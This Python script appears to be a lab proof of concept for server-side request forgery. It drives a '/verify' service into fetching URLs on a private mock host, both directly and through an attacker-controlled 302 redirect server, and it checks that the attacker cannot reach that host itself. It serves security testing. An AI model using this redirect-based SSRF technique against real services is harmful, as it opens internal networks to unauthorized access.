#!/usr/bin/env python3
"""Safe, low-volume /verify private-network reachability test."""
import datetime
import http.server
import json
import os
import socket
import threading
import time
import urllib.error
import urllib.request
import uuid

RUN = os.environ.get("LAB_RUN_ID", uuid.uuid4().hex[:12])
VERIFIER = "http://verifier:3000"
PRIVATE_IP = "172.30.241.20"
ATTACKER_IP = "172.30.240.20"
PRIVATE_URL = "http://mock-private:8080"
PROOF_PATH = "/fixtures/basic-4-proof.json"
with open(PROOF_PATH, encoding="utf-8") as f:
    proof_json = json.load(f)


def stamp(message):
    print(f"{datetime.datetime.now(datetime.timezone.utc).isoformat()} {message}", flush=True)


class RedirectHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        target = f"{PRIVATE_URL}/artifact/{RUN}-redirect/pkv"
        stamp(f"redirect_server GET {self.path} -> 302 {target}")
        self.send_response(302)
        self.send_header("Location", target)
        self.end_headers()

    def log_message(self, *_args):
        pass


redirect_server = http.server.ThreadingHTTPServer(("0.0.0.0", 8081), RedirectHandler)
threading.Thread(target=redirect_server.serve_forever, daemon=True).start()


def get(url, timeout=4):
    with urllib.request.urlopen(url, timeout=timeout) as response:
        return response.status, response.read().decode("utf-8", "replace")


def post_verify(label, pkv_url, r1cs_url):
    body = {
        "pkvUrl": pkv_url,
        "r1csUrl": r1cs_url,
        "np": proof_json,
        "metadata": {"requestId": f"private-ssrf-{RUN}-{label}"},
    }
    raw = json.dumps(body).encode()
    req = urllib.request.Request(VERIFIER + "/verify", data=raw, headers={"Content-Type": "application/json"}, method="POST")
    stamp(f"POST /verify label={label} request_id=private-ssrf-{RUN}-{label} pkvUrl={pkv_url} r1csUrl={r1cs_url}")
    try:
        with urllib.request.urlopen(req, timeout=30) as response:
            status, response_body = response.status, response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        status, response_body = e.code, e.read().decode("utf-8", "replace")
    stamp(f"response label={label} HTTP {status} body={response_body!r}")


stamp(f"RUN_ID={RUN}")
status, health = get(VERIFIER + "/health")
stamp(f"verifier health HTTP {status} body={health!r}")

try:
    with socket.create_connection((PRIVATE_IP, 8080), timeout=2):
        stamp("NEGATIVE_CONTROL unexpected direct private mock connection succeeded")
        raise SystemExit("attacker unexpectedly reached private mock directly")
except OSError as e:
    stamp(f"NEGATIVE_CONTROL direct private mock connection blocked: {type(e).__name__}: {e}")

# Direct caller-supplied artifact URLs, with fresh paths to avoid cache hits.
post_verify(
    "direct",
    f"{PRIVATE_URL}/artifact/{RUN}-direct/pkv",
    f"{PRIVATE_URL}/artifact/{RUN}-direct/r1cs",
)

# Attacker-facing controlled 302 redirects the verifier to the private mock.
post_verify(
    "redirect",
    f"http://{ATTACKER_IP}:8081/redirect/{RUN}",
    f"{PRIVATE_URL}/artifact/{RUN}-redirect/r1cs",
)
stamp("RESULT completed both low-volume requests")
